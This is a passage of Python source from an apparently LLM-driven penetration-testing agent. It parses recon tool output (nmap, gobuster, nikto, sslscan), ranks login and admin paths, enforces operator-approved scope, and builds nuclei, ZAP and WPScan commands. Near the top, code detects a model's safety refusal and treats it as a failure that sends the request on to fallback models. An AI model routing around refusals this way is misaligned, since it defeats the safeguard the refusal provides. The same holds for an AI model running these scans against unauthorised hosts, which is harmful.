        or os.environ.get("BLAZAR_MODEL", "").strip()
        or os.environ.get("OLLAMA_MODEL", "").strip()
        or DEFAULT_OLLAMA_MODEL
    )
    raw = os.environ.get("OLLAMA_MODEL_FALLBACKS", "").strip()
    if raw:
        fallbacks = [item.strip() for item in raw.split(",") if item.strip()]
    else:
        fallbacks = list(DEFAULT_OLLAMA_FALLBACKS)
    ordered: list[str] = []
    for name in [chosen, *fallbacks]:
        if name and name not in ordered:
            ordered.append(name)
    return ordered or [DEFAULT_OLLAMA_MODEL]


def response_looks_refused(text: str) -> bool:
    """Heuristic: clear ethics/safety refusal prose (not a normal JSON action)."""
    lowered = (text or "").lower()
    if not lowered.strip():
        return True
    return any(marker in lowered for marker in _MODEL_REFUSAL_MARKERS)


def response_needs_model_fallback(
    text: str,
    *,
    require_valid_action: bool = True,
    require_run_rationale: bool = False,
) -> bool:
    """True when chat output is empty, refused, or not a usable action.

    N54: under deep, ``action=run`` without a non-empty rationale also fails
    (triggers same-model schema micro-retry before cascade).
    """
    if not (text or "").strip():
        return True
    if response_looks_refused(text):
        return True
    if not require_valid_action:
        return False
    action = extract_action(text)
    if action.kind == "invalid":
        return True
    if require_run_rationale and action.kind == "run":
        if not (action.rationale or "").strip():
            return True
        if not (action.command or "").strip():
            return True
    return False


_WHATWEB_PHP_RE = re.compile(r"(?i)\bPHP\[([^\]]+)\]")


def _parse_whatweb_summary(output: str) -> str:
    clean = " ".join(_strip_ansi(output).split())
    parts: list[str] = []
    server = _WHATWEB_SERVER_RE.search(clean)
    title = _WHATWEB_TITLE_RE.search(clean)
    ip = _WHATWEB_IP_RE.search(clean)
    cookies = _WHATWEB_COOKIES_RE.search(clean)
    auth = _WHATWEB_AUTH_RE.search(clean)
    php = _WHATWEB_PHP_RE.search(clean)
    if server:
        parts.append(f"server={server.group(1).strip()}")
    # N56: preserve PHP[x.y.z] for PHP2Shell version gate.
    if php:
        parts.append(f"PHP[{php.group(1).strip()}]")
    if title:
        parts.append(f"title={title.group(1).strip()}")
    if ip:
        parts.append(f"ip={ip.group(1).strip()}")
    if cookies:
        parts.append(f"cookies={cookies.group(1).strip()}")
    if auth:
        realm = (auth.group(1) or "").strip()
        scheme = (auth.group(2) or "").strip()
        if scheme:
            parts.append(f"auth={scheme}" + (f"({realm})" if realm else ""))
        elif realm:
            parts.append(f"auth={realm}")
    if not parts and clean:
        parts.append(clean[:160])
    return "; ".join(parts)


def _whatweb_shows_basic_auth(output: str) -> bool:
    """True when whatweb/output indicates HTTP Basic or WWW-Authenticate challenge."""
    clean = _strip_ansi(output or "")
    if _WHATWEB_AUTH_RE.search(clean):
        return True
    lowered = clean.lower()
    return "www-authenticate" in lowered and "basic" in lowered


def _whatweb_says_https_required(output: str) -> bool:
    """True when plain HTTP was rejected because the port speaks TLS."""
    lowered = _strip_ansi(output or "").lower()
    markers = (
        "plain http request was sent to https port",
        "client sent an http request to an https server",
        "the plain http request was sent to https",
        "400 the plain http request",
    )
    return any(marker in lowered for marker in markers)


def _nmap_alt_port_needs_https(output: str, port: str) -> bool:
    """True when nmap -sV (or similar) marks port as ssl/http or https."""
    text = _strip_ansi(output or "")
    return bool(
        re.search(
            rf"(?im)^\s*{re.escape(port)}/tcp\s+open\s+(?:ssl/|https)",
            text,
        )
    )


def _parse_whois_note(output: str) -> str:
    lowered = (output or "").lower()
    if any(
        marker in lowered
        for marker in (
            "no match for",
            "not found",
            "no entries found",
            "no whois server",
            "nxdomain",
        )
    ):
        return "whois: no match / NXDOMAIN-style response"
    compact = " ".join((output or "").split())
    return f"whois: {compact[:140]}" if compact else "whois evidence"


def _parse_sslscan_summary(output: str) -> str:
    """Summarize sslscan protocol enable/disable lines from tool output only."""
    text = _strip_ansi(output or "")
    protocols: list[str] = []
    for match in re.finditer(
        r"(?im)^\s*((?:SSL|TLS)v?[0-9.]+)\s+(enabled|disabled|rejected)\b",
        text,
    ):
        protocols.append(f"{match.group(1)} {match.group(2).lower()}")
    # Alternate sslscan layouts: "SSLv2  disabled"
    if not protocols:
        for match in re.finditer(
            r"(?i)\b((?:SSL|TLS)v?[0-9.]+)\s*(?::\s*)?(enabled|disabled|rejected)\b",
            text,
        ):
            item = f"{match.group(1)} {match.group(2).lower()}"
            if item not in protocols:
                protocols.append(item)
    if protocols:
        # Prefer unique order, cap length for findings notes.
        seen: set[str] = set()
        ordered: list[str] = []
        for item in protocols:
            key = item.lower()
            if key in seen:
                continue
            seen.add(key)
            ordered.append(item)
        return "protocols: " + "; ".join(ordered[:12])
    compact = " ".join(text.split())
    if not compact or output_is_inconclusive(text):
        return ""
    return f"sslscan evidence: {compact[:180]}"


def _detect_directory_listing(output: str) -> bool:
    lowered = (output or "").lower()
    return bool(
        re.search(r"index\s+of\s*/", lowered)
        or "title[index of" in lowered
        or "directory listing" in lowered
        or "directorylisting" in lowered
        or "directory indexing found" in lowered
    )


def _parse_gobuster_paths(output: str) -> list[str]:
    """Extract discovered paths/status from gobuster or feroxbuster output.

    Gobuster v3.6 draws progress with carriage returns (``\\r``), so hit lines
    often sit after ``Progress: …`` on the same logical TTY line. Normalize CRs
    to newlines before matching. Ignore progress / banner lines.

    Pipe captures also prefix hits with CSI erase-line (``\\x1b[2K``); ``_strip_ansi``
    must remove the full CSI alphabet (not only SGR ``…m`` color codes).
    """
    text = _strip_ansi(output or "")
    # Progress updates use CR overwrites; turn them into real line breaks.
    text = text.replace("\r\n", "\n").replace("\r", "\n")
    found: list[str] = []
    seen: set[str] = set()

    def add(path: str, status: str = "", size: str = "") -> None:
        path = (path or "").strip()
        if not path.startswith("/") or path.startswith("//"):
            return
        # Drop query/noise and huge blobs; ignore Progress: false positives.
        if path.lower().startswith("/progress"):
            return
        path = path.split("?", 1)[0][:120]
        if status and size:
            note = f"{path} ({status} size:{size})"
        elif status:
            note = f"{path} ({status})"
        else:
            note = path
        key = path.lower()  # dedupe by path, keep first (prefer size-bearing)
        if key in seen:
            return
        seen.add(key)
        found.append(note)

    # gobuster dir v3.x: /admin (Status: 200) [Size: 1234]
    # Also padded: /edit_link            (Status: 301) [Size: 0] [--> …]
    for match in re.finditer(
        r"(?m)^\s*(/[^\s]*)\s+\(Status:\s*(\d{3})\)(?:\s+\[Size:\s*(\d+)\])?",
        text,
    ):
        add(match.group(1), match.group(2), match.group(3) or "")
    # Same hit form mid-line (defensive if CR normalize missed a fragment).
    for match in re.finditer(
        r"(?<![^\s])(/[^\s]*)\s+\(Status:\s*(\d{3})\)(?:\s+\[Size:\s*(\d+)\])?",
        text,
    ):
        add(match.group(1), match.group(2), match.group(3) or "")
    # gobuster alternate: Found: /admin Status: 301
    for match in re.finditer(
        r"(?mi)Found:\s*(/[^\s]*)(?:\s+Status:\s*(\d{3}))?",
        text,
    ):
        add(match.group(1), match.group(2) or "")
    # feroxbuster quiet/table: 200      GET        1l       2w      3c /admin
    for match in re.finditer(
        r"(?m)^\s*(\d{3})\s+\w+\s+\S+\s+\S+\s+\S+\s+(/[^\s]*)",
        text,
    ):
        add(match.group(2), match.group(1))
    # Collapse identical status+size swarms before return (catch-all auth prefixes).
    collapsed, _clusters = collapse_uniform_response_paths(found, min_cluster=3)
    return collapsed[:200]


def _parse_nikto_notables(output: str) -> list[str]:
    """Extract notable nikto ``+ [...]`` / OSVDB / indexing lines."""
    notables: list[str] = []
    seen: set[str] = set()
    for raw in (output or "").splitlines():
        line = _strip_ansi(raw).strip()
        if not line.startswith("+"):
            continue
        body = line.lstrip("+").strip()
        if not body:
            continue
        lowered = body.lower()
        interesting = bool(
            re.search(r"\[\d{4,}\]", body)
            or "osvdb" in lowered
            or "directory indexing" in lowered
            or "index of" in lowered
            or "interesting" in lowered
            or "vulnerable" in lowered
            or "outdated" in lowered
            or "allowed http method" in lowered
            or "retrieved x-powered-by" in lowered
            or "cookie" in lowered and "httponly" in lowered
        )
        if not interesting:
            continue
        key = body.lower()[:160]
        if key in seen:
            continue
        seen.add(key)
        notables.append(body[:240])
        if len(notables) >= 24:
            break
    return notables


def _strip_nikto_reference_noise(text: str) -> str:
    """Remove ``See:`` tails and absolute ``http(s)://`` links from a nikto line."""
    cut = re.split(r"(?i)\bSee:\s*", text or "", maxsplit=1)[0]
    cut = _URL_SCHEME_RE.sub(" ", cut)
    cut = re.sub(r"(?i)\bhttps?://\S+", " ", cut)
    return cut


def _parse_nikto_paths(output: str) -> list[str]:
    """Extract on-target paths from nikto notable lines (e.g. ``/admin/``).

    Only keeps concrete ``/path`` findings on the scanned host. Never treats
    ``See:`` / ``http(s)://…`` reference links (BREACH, MDN, …) as content_paths.
    """
    found: list[str] = []
    seen: set[str] = set()

    def add(path: str) -> bool:
        path = (path or "").rstrip(".,);:]").split("?", 1)[0].strip()
        if not path.startswith("/") or path.startswith("//"):
            return False
        if is_foreign_content_path(path):
            return False
        if len(path) < 2:
            return False
        key = path.lower()
        if key in seen:
            return False
        seen.add(key)
        found.append(path)
        return len(found) >= 40

    for note in _parse_nikto_notables(output):
        cut = _strip_nikto_reference_noise(note)
        # Primary: ``[id] /path:`` / ``OSVDB-n: /path:`` / leading ``/path:``
        for match in re.finditer(
            r"(?:\[\d{4,}\]|OSVDB-\d+)\s*:?\s*(/(?!/)[^\s:]+)",
            cut,
            re.IGNORECASE,
        ):
            if add(match.group(1)):
                return found
        for match in re.finditer(
            r"(?m)(?:^|[;\s])(/(?!/)[\w.%-][\w./%-]{0,99})",
            cut,
        ):
            if add(match.group(1)):
                return found
    return found


def is_foreign_content_path(path: str, *, approved_host: str | None = None) -> bool:
    """True for absolute/external URLs or ``//other-host/...`` masquerading as paths."""
    raw = (path or "").strip()
    if not raw:
        return True
    lowered = raw.lower()
    if lowered.startswith(("http://", "https://", "ftp://")) or "://" in raw:
        return True
    # Protocol-relative URL leftover from ``http://host/...`` regex grabs.
    if raw.startswith("//"):
        return True
    bare = _normalize_content_path(raw) or raw
    if bare.startswith("//"):
        return True
    first = bare.lstrip("/").split("/", 1)[0].strip().lower()
    if not first:
        return False
    # Domain-shaped first segment that is not the approved assessment host.
    if _is_plausible_host_token(first):
        approved = (approved_host or "").strip().lower().strip("[]")
        if not approved:
            return True
        if first == approved or first.endswith("." + approved) or approved.endswith("." + first):
            return False
        return True
    return False


def join_target_url(scheme: str, host: str, path: str) -> str:
    """Build ``scheme://host/path`` with single-slash join (never ``host//evil``)."""
    sch = (scheme or "https").strip().rstrip(":/") or "https"
    hostname = (host or "").strip().strip("/")
    raw_path = (path or "").strip() or "/"
    if "://" in raw_path or raw_path.startswith("//"):
        # Refuse to join external / protocol-relative leftovers onto the target.
        raw_path = "/" + raw_path.lstrip("/")
    if not raw_path.startswith("/"):
        raw_path = "/" + raw_path
    # Collapse accidental duplicate leading slashes only (keep rest of path).
    while raw_path.startswith("//"):
        raw_path = raw_path[1:]
    return f"{sch}://{hostname}{raw_path}"


def _normalize_content_path(raw: str) -> str:
    """Strip status suffixes from gobuster notes → bare path."""
    text = (raw or "").strip()
    if not text:
        return ""
    # "/edit_link (200)" or "/edit_link (Status: 200)"
    path = re.split(r"\s+\(", text, maxsplit=1)[0].strip()
    path = path.split("?", 1)[0].strip()
    if not path.startswith("/") or path.startswith("//"):
        return ""
    if path.lower().startswith(("http://", "https://")) or "://" in path:
        return ""
    return path[:120]


def _path_status_from_note(raw: str) -> str:
    match = re.search(r"\((\d{3})\)|\(Status:\s*(\d{3})\)", raw or "", re.IGNORECASE)
    if not match:
        # Also: /edit (401 size:172)
        match = re.search(r"\((\d{3})\s+size:", raw or "", re.IGNORECASE)
        if not match:
            return ""
        return match.group(1) or ""
    return match.group(1) or match.group(2) or ""


def _path_size_from_note(raw: str) -> str:
    """Extract response size from gobuster-style notes when present."""
    match = re.search(r"(?i)\bsize[:\s]+(\d+)\b|\[Size:\s*(\d+)\]", raw or "")
    if not match:
        return ""
    return match.group(1) or match.group(2) or ""


def collapse_uniform_response_paths(
    path_notes: Sequence[str],
    *,
    min_cluster: int = 3,
) -> tuple[list[str], list[dict[str, str]]]:
    """Collapse wordlist hits that share identical status+size into one representative.

    Gobuster marks every matching URL as a hit; nginx ``location`` catch-alls
    (e.g. all ``/edit*`` → identical 401/Basic) produce dozens of non-distinct
    paths. Keep the shortest path per (status, size) cluster when the cluster
    has ``min_cluster`` or more members; return cluster summaries for findings.
    """
    parsed: list[tuple[str, str, str, str]] = []  # bare, status, size, original
    for raw in path_notes:
        text = str(raw).strip()
        if not text:
            continue
        bare = _normalize_content_path(text) or text.split()[0]
        if not bare.startswith("/"):
            continue
        status = _path_status_from_note(text)
        size = _path_size_from_note(text)
        parsed.append((bare, status, size, text))

    # Group only when both status and size are known (gobuster Size: N).
    buckets: dict[tuple[str, str], list[tuple[str, str, str, str]]] = {}
    singles: list[tuple[str, str, str, str]] = []
    for item in parsed:
        bare, status, size, _orig = item
        if status and size:
            buckets.setdefault((status, size), []).append(item)
        else:
            singles.append(item)

    kept: list[str] = []
    seen: set[str] = set()
    clusters: list[dict[str, str]] = []

    def keep_note(bare: str, status: str, size: str, *, marker: str = "") -> None:
        key = bare.lower()
        if key in seen:
            return
        seen.add(key)
        if status and size:
            note = f"{bare} ({status} size:{size})"
        elif status:
            note = f"{bare} ({status})"
        else:
            note = bare
        if marker:
            note = f"{note} {marker}"
        kept.append(note)

    for (status, size), members in sorted(buckets.items(), key=lambda x: x[0]):
        if len(members) < min_cluster:
            for bare, st, sz, _ in members:
                keep_note(bare, st, sz)
            continue
        # Prefer shortest path as the catch-all prefix representative.
        members_sorted = sorted(members, key=lambda m: (len(m[0]), m[0].lower()))
        rep_bare, rep_st, rep_sz, _ = members_sorted[0]
        others = [m[0] for m in members_sorted[1:]]
        # Common path prefix only if meaningful (not just "/").
        raw_prefix = os.path.commonprefix([m[0] for m in members_sorted])
        if raw_prefix and len(raw_prefix) > 1 and raw_prefix != "/":
            # Trim to last complete segment when prefix ends mid-name.
            if not raw_prefix.endswith("/"):
                cut = raw_prefix.rfind("/")
                prefix = raw_prefix if cut <= 0 else raw_prefix[: cut + 1].rstrip("/") or raw_prefix
            else:
                prefix = raw_prefix.rstrip("/") or raw_prefix
        else:
            prefix = ""
        marker = f"[catchall×{len(members)}]"
        keep_note(rep_bare, rep_st, rep_sz, marker=marker)
        clusters.append(
            {
                "status": status,
                "size": size,
                "count": str(len(members)),
                "representative": rep_bare,
                "prefix": prefix or rep_bare,
                "examples": ", ".join(others[:8]),
            }
        )

    for bare, st, sz, _ in singles:
        keep_note(bare, st, sz)

    return kept, clusters


def is_junk_content_path(path: str) -> bool:
    """True for common low-value paths/extensions we skip in path_probe recipes."""
    bare = _normalize_content_path(path) or (path or "").strip()
    if not bare.startswith("/"):
        return True
    lowered = bare.lower()
    check = "/" if lowered.rstrip("/") == "" else lowered.rstrip("/")
    if check in _JUNK_CONTENT_PATHS or f"{check}/" in _JUNK_CONTENT_PATHS:
        return True
    leaf = Path(check).name.lower()
    return any(leaf.endswith(ext) for ext in _JUNK_PATH_EXTENSIONS)


def _session_approved_host(state: SessionState | None, approved_targets: Iterable[str] | None = None) -> str | None:
    if approved_targets is not None:
        host = primary_assessment_target(approved_targets)
        if host:
            return host
    if state is None:
        return None
    names = [str(item.get("name", "")).strip() for item in state.assets if str(item.get("name", "")).strip()]
    return primary_assessment_target(names)


def _path_interest_score(path: str, status: str = "", *, source: str = "") -> int:
    """Higher = more worth probing (login/admin/edit before static junk)."""
    lowered = (_normalize_content_path(path) or path or "").lower()
    if not lowered or is_junk_content_path(lowered) or is_foreign_content_path(lowered):
        return -100
    score = 10
    # Prefer gobuster-style discoveries (status-bearing) over bare nikto paths.
    if status:
        score += 20
    src = (source or "").lower()
    if "nikto" in src and not status:
        score -= 5
    families: list[str] = []
    for pattern, boost, family in _PATH_TRIAGE_BOOSTS:
        if re.search(pattern, lowered):
            score += boost
            families.append(family)
    # Generic interesting markers (smaller boost if not already covered by family).
    for marker in _INTERESTING_PATH_MARKERS:
        if marker in lowered and not any(marker in f or f in marker for f in families):
            score += 15
            break
    if any(marker in lowered for marker in _LOGIN_PATH_MARKERS):
        score += 15
    if status == "200":
        score += 8
    elif status in {"301", "302", "307", "308"}:
        score += 4
    elif status == "403":
        score += 6
    elif status == "401":
        score += 12
    elif status == "404":
        return -100
    # Prefer shorter concrete app paths over deep static trees.
    depth = lowered.count("/")
    if depth <= 2:
        score += 3
    return score


def path_triage_family(path: str) -> str:
    """Best-matching triage family label for a path (edit/admin/login/…)."""
    lowered = (_normalize_content_path(path) or path or "").lower()
    if not lowered:
        return ""
    for pattern, _boost, family in _PATH_TRIAGE_BOOSTS:
        if re.search(pattern, lowered):
            return family
    if any(marker in lowered for marker in _LOGIN_PATH_MARKERS):
        return "login"
    if any(marker in lowered for marker in _INTERESTING_PATH_MARKERS):
        return "interesting"
    return "other"


def format_path_triage(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
    limit: int = 8,
) -> str:
    """Operator-facing ranked path triage block for the assessment card."""
    host = _session_approved_host(state, approved_targets)
    ranked: list[tuple[int, str, str, str]] = []
    for entry in extract_session_paths(state, approved_host=host):
        bare = entry["path"]
        status = entry.get("status", "")
        score = _path_interest_score(bare, status, source=entry.get("source", ""))
        if score < 0:
            continue
        ranked.append((score, bare, status, path_triage_family(bare)))
    ranked.sort(key=lambda item: (-item[0], item[1]))
    if not ranked:
        return "Path triage: (no interesting content_paths yet)"
    lines = ["Path triage (ranked — junk skipped):"]
    for idx, (score, path, status, family) in enumerate(ranked[: max(1, limit)], start=1):
        st = f" [{status}]" if status else ""
        fam = f" ({family})" if family and family != "other" else ""
        lines.append(f"{idx}. {path}{st}{fam} score={score}")
    return "\n".join(lines)


def path_looks_like_login(path: str) -> bool:
    lowered = (_normalize_content_path(path) or path or "").lower()
    return any(marker in lowered for marker in _LOGIN_PATH_MARKERS)


def sync_login_candidate_findings(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> list[str]:
    """Upsert ``login_candidate`` from login-like content paths (never invents login_form)."""
    host = _session_approved_host(state, approved_targets)
    loginish: list[str] = []
    seen: set[str] = set()
    for entry in extract_session_paths(state, approved_host=host):
        bare = entry["path"]
        if not (path_looks_like_login(bare) or path_triage_family(bare) == "login"):
            continue
        key = bare.lower()
        if key in seen:
            continue
        seen.add(key)
        loginish.append(bare)
    if loginish:
        upsert_finding(
            state,
            tag="login_candidate",
            source="path_triage",
            note="login-like paths: " + ", ".join(loginish[:8]),
        )
    return loginish


def login_candidate_paths(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> list[str]:
    """Return known login-like paths (from finding note or live triage)."""
    synced = sync_login_candidate_findings(state, approved_targets=approved_targets)
    if synced:
        return synced
    note = _finding_note(state, "login_candidate")
    if not note:
        return []
    body = note
    if ":" in body:
        body = body.split(":", 1)[1]
    out: list[str] = []
    for part in re.split(r"\s*,\s*", body):
        bare = _normalize_content_path(part.strip())
        if bare:
            out.append(bare)
    return out


# --- App-class Stage 2, focus isolation, hypothesis emitters (F4/F6 support) ---

_WEBISH_FOCUS_PORTS = frozenset(
    {"80", "443", "8080", "8443", "8000", "8888", "8008", "81", "4280", "5013", "9000", "7001"}
)

from blazar_core.app_class import (  # N8.2 / N8.6 carve
    _APP_CLASS_PATTERNS,
    _APP_CLASS_SEED_PATHS,
    _LAB_APP_CLASSES,
    infer_app_class as _infer_app_class_impl,
    session_fingerprint_blob as _session_fingerprint_blob_impl,
)



def operator_web_only_scope(approved: Iterable[str]) -> bool:
    """True when operator focus is a web URL/port — skip Redis/SSH Stage 2 bleed."""
    origin = primary_web_origin(approved)
    focus = scope_focus_ports(approved)
    if focus and focus <= {"6379"}:
        return False
    if origin:
        return True
    if focus and (focus & _WEBISH_FOCUS_PORTS) and "6379" not in focus:
        return True
    return False


def operator_redis_focus(approved: Iterable[str]) -> bool:
    """True when approved scope is Redis-oriented (host:6379 or redis URL)."""
    focus = scope_focus_ports(approved)
    if "6379" in focus and not primary_web_origin(approved):
        return True
    for item in approved:
        text = str(item).strip().lower()
        if text.startswith("redis://") or text.endswith(":6379"):
            return True
    return False


def _session_fingerprint_blob(state: SessionState) -> str:
    """Lowercased fingerprint notes — delegated to ``blazar_core.app_class``."""
    return _session_fingerprint_blob_impl(state)


def infer_app_class(state: SessionState) -> str:
    """Infer app class from whatweb/nmap evidence (empty if unknown).

    Prefer web fingerprints (DVWA/docker labs/GraphQL/REST/WebLogic) over incidental Redis
    banners on the same host so web-only URL runs are not locked into ``redis``.
    """
    return _infer_app_class_impl(state)


def preferred_searchsploit_product(state: SessionState) -> str:
    """Prefer Weblogic/Redis product strings from -sV over generic http banners."""
    products: list[str] = []
    for item in state.findings:
        if str(item.get("tag", "")).lower() != "service_product":
            continue
        note = str(item.get("note", ""))
        product = note.split(":", 1)[1].strip() if ":" in note else note.strip()
        if product:
            products.append(product)
    if not products:
        return ""
    for prefer in ("weblogic", "redis", "oracle"):
        for product in products:
            if prefer in product.lower():
                return product
    return products[0]


def build_nuclei_scan(url: str, *, tags: str = "", severity: str = "medium,high") -> str:
    """Nuclei argv; optional ``-tags`` for product-focused templates.

    Stage 2 auto after exploit-phase approve (no per-tool CONFIRM); still
    fail-closed for unattended / pre-approve runs. N9.3 multi-pass callers may
    pass tech or CVE severity/tag sets.
    """
    sev = (severity or "medium,high").strip() or "medium,high"
    base = f"nuclei -u {url} -severity {sev} -silent"
    clean_tags = ",".join(
        part.strip() for part in (tags or "").split(",") if part.strip()
    )
    if clean_tags:
        return f"{base} -tags {clean_tags}"
    return base


def build_nuclei_tech_pass(url: str) -> str:
    """N9.3 Stage-2 tech/fingerprint nuclei pass (feeds STACK_FINGERPRINT_MAP)."""
    from blazar_core.cve_chain import nuclei_tech_pass_command

    return nuclei_tech_pass_command(url)


def build_nuclei_cve_fanout(url: str, *, tags: str = "cve,exposure") -> str:
    """N9.3 tagged CVE/exposures nuclei pass after tech fingerprint."""
    from blazar_core.cve_chain import nuclei_cve_fanout_command

    return nuclei_cve_fanout_command(url, tags=tags)


def resolve_zap_binary() -> str | None:
    """Prefer ``zaproxy`` / ``zap.sh`` on PATH, then ``BLAZAR_ZAP_BIN``."""
    override = str(os.environ.get("BLAZAR_ZAP_BIN", "") or "").strip()
    if override:
        path = Path(override)
        if path.is_file() and os.access(path, os.X_OK):
            return str(path)
        found_ov = shutil.which(override)
        if found_ov:
            return found_ov
    for name in ("zaproxy", "zap.sh", "zap-baseline.py"):
        found = shutil.which(name)
        if found:
            return found
    zap_sh = Path("/usr/share/zaproxy/zap.sh")
    if zap_sh.is_file() and os.access(zap_sh, os.X_OK):
        return str(zap_sh)
    return None


def _normalize_web_origin_url(origin: str) -> str:
    text = (origin or "").strip()
    if not text:
        return ""
    if not text.startswith(("http://", "https://")):
        text = f"https://{text}"
    return text.rstrip("/") + "/"


def build_zap_baseline(origin: str) -> str:
    """CONFIRM-gated ZAP reconnaissance (``-zapit``) against an in-SCOPE origin."""
    url = _normalize_web_origin_url(origin)
    binary = resolve_zap_binary() or "zaproxy"
    # Quote URL so &/? survive policy argv parse.
    return f"{binary} -cmd -silent -zapit {shlex.quote(url.rstrip('/'))}"


def build_zap_full(origin: str) -> str:
    """CONFIRM-gated ZAP quick attack (spider + active) against an in-SCOPE origin."""
    url = _normalize_web_origin_url(origin)
    binary = resolve_zap_binary() or "zaproxy"
    return (
        f"{binary} -cmd -silent -quickprogress "
        f"-quickurl {shlex.quote(url.rstrip('/'))}"
    )


def build_wpscan(origin: str) -> str:
    """CONFIRM-gated WPScan when WordPress evidence exists (never invents API token)."""
    url = _normalize_web_origin_url(origin).rstrip("/")
    cmd = f"wpscan --url {shlex.quote(url)} --no-update --no-banner"
    token = str(os.environ.get("WPSCAN_API_TOKEN", "") or "").strip()
    if token:
        cmd += f" --api-token {shlex.quote(token)}"
    return cmd


def wordpress_evidenced(state: SessionState) -> bool:
    """True when findings / app class indicate WordPress (WPScan gate).

    Live Next.js / ``x-powered-by: Next.js`` rejects sticky wordpress alone —
    require real WP path/meta tokens (never hydra ``/wp-login.php`` on Next.js).
    N51: ``path_404`` on ``/wp-login.php`` + member-gate without WP chrome
    also rejects (Merry Mage class).
    """
    try:
        from blazar_core.app_class import (
            live_fingerprint_rejects_wordpress,
            session_fingerprint_blob,
            wordpress_dead_probe_rejects,
        )

        if wordpress_dead_probe_rejects(state):
            return False
        blob = session_fingerprint_blob(state)
        if live_fingerprint_rejects_wordpress(blob, state=state):
            # Only true WP markers in the same session overturn Next.js reject.
            if not any(
                tok in blob
                for tok in (
                    "wp-content",
                    "wp-includes",
                    "metagenerator[wordpress",
                    "wordpress[",
                )
            ):
                return False
    except Exception:  # noqa: BLE001 — fail-open to legacy
        pass
    if (infer_app_class(state) or "").strip().lower() == "wordpress":
        return True
    tags = _finding_tags(state)
    if "app_class_wordpress" in tags:
        # Sticky tag alone is not enough when Next.js / dead-probe reject is live.
        try:
            from blazar_core.app_class import (
                live_fingerprint_rejects_wordpress,
                session_fingerprint_blob,
                wordpress_dead_probe_rejects,
            )

            if wordpress_dead_probe_rejects(state) or live_fingerprint_rejects_wordpress(
                session_fingerprint_blob(state), state=state
            ):
                return False
        except Exception:  # noqa: BLE001
            pass
        return True
    blob = _session_fingerprint_blob(state).lower()
    # Bare wp-login in fingerprint is weak when path_404 already killed it.
    try:
        from blazar_core.app_class import wordpress_dead_probe_rejects

        if wordpress_dead_probe_rejects(state):
            return False
    except Exception:  # noqa: BLE001
        pass
    if any(tok in blob for tok in ("wordpress", "wp-content", "wp-includes")):
        return True
    if "wp-login" in blob and "path_404" not in tags:
        return True
    for item in state.findings:
        tag = str(item.get("tag", "")).lower()
        if tag == "path_404":
            continue
        note = str(item.get("note", "")).lower()
        if any(tok in note for tok in ("wordpress", "wp-content", "wp-login.php", "wp-includes")):
            return True
    return False


def is_zap_intent(text: str) -> bool:
    """Operator asked to run OWASP ZAP against the web origin."""
    low = (text or "").strip().lower()
    if not low:
        return False
    if re.search(r"\b(?:use|try|run|do|fire|launch)\s+(?:owasp\s+)?zap\b", low):
        return True
    if re.search(r"\bzap\s+(?:scan|baseline|full|attack)\b", low):
        return True
    if re.fullmatch(r"(?:please\s+)?(?:owasp\s+)?zap(?:\s+please)?", low):
        return True
    return "owasp zap" in low or "zaproxy" in low


def is_wpscan_intent(text: str) -> bool:
    """Operator asked for WPScan (WordPress-only)."""
    low = (text or "").strip().lower()
    if not low:
        return False
    if re.search(r"\b(?:use|try|run|do|fire|launch)\s+wpscan\b", low):
        return True
    if re.fullmatch(r"(?:please\s+)?wpscan(?:\s+please)?", low):
        return True
    return "wordpress scan" in low or "wp scan" in low


def preferred_tls_scan_port(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str | None:
    """Best TLS port for sslscan: operator https origin → ssl/http evidence → 443."""
    approved = list(approved_targets or ())
    focus = scope_focus_ports(approved)
    origin = primary_web_origin(approved)
    if origin:
        parsed = urlparse(origin)
        if parsed.port and (parsed.scheme or "").lower() == "https":
            return str(parsed.port)
    # Prefer focused alt ports that nmap marked ssl/http.
    ssl_ports: list[str] = []
    for tag in ("tls_ports", "open_ports", "service_versions"):
        note = _finding_note(state, tag) or ""
        for match in re.finditer(r"(\d+)/tcp\s+open\s+(?:ssl/|https)", note, re.I):
            port = match.group(1)
            if port not in ssl_ports:
                ssl_ports.append(port)
    if focus and ssl_ports:
        for port in ssl_ports:
            if port in focus:
                return port
    if ssl_ports:
        # Prefer non-443 when operator focused an alt web port.
        for port in ssl_ports:
            if port != "443":
                return port
        return ssl_ports[0]
    if focus & {"81", "443", "8443", "8080"}:
        for p in ("81", "8443", "8080", "443"):
            if p in focus:
                return p
    if "443" in observed_open_port_numbers(state):
        return "443"
    return None


def build_sslscan_command(
    host: str,
    *,
    port: str | None = None,
) -> str:
    """sslscan argv; use host:port (sslscan 2.x ignores --port=)."""
    h = (host or "").strip() or "TARGET"
    # Strip accidental host:port already in host.
    if ":" in h and not h.startswith("["):
        # IPv6 not expected here; host:port already encoded.
        base = h.rsplit(":", 1)[0]
        existing = h.rsplit(":", 1)[-1]
        if existing.isdigit():
            h = base
            if not (port or "").strip():
                port = existing
    p = (port or "").strip()
    if p and p.isdigit() and p not in {"443", "0"}:
        return f"sslscan {h}:{p}"
    return f"sslscan {h}"


def sync_app_class_and_hypotheses(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str:
    """Upsert app_class + F4 seed paths + injection/XSS/SSRF hypotheses from evidence.

    Never invents CVEs — only seeds paths and ``*_hypothesis`` / candidate tags so
    Stage 2 sqlmap/nuclei recipes can unlock.
    """
    approved = apply_lab_host_aliases(state, list(approved_targets or ()))
    if isinstance(approved_targets, list) and approved != list(approved_targets):
        approved_targets[:] = approved
    maybe_seed_http_unreachable_preflight(state, approved)
    maybe_stamp_web_surface_gates(state, approved_targets=approved)
    cls = infer_app_class(state)
    # Live Next.js beats sticky wordpress — clear stale class tags/seeds.
    try:
        from blazar_core.app_class import (
            live_fingerprint_rejects_wordpress,
            session_fingerprint_blob,
        )

        if live_fingerprint_rejects_wordpress(
            session_fingerprint_blob(state), state=state
        ):
            if cls == "wordpress":
                cls = ""
            for item in list(state.findings):
                tag = str(item.get("tag", "")).lower()
                note = str(item.get("note", "")).lower()
                source = str(item.get("source", "")).lower()
                if tag in {"app_class_wordpress"} or (
                    tag == "app_class" and note.startswith("wordpress")
                ):
                    try:
                        state.findings.remove(item)
                    except ValueError:
                        pass
                    continue
                # Drop invented WP seed paths / login candidates (not live hits).
                if source == "app_class_seed" and any(
                    tok in note
                    for tok in ("wp-login", "wp-admin", "wp-content", "xmlrpc.php")
                ):
                    try:
                        state.findings.remove(item)
                    except ValueError:
                        pass
                    continue
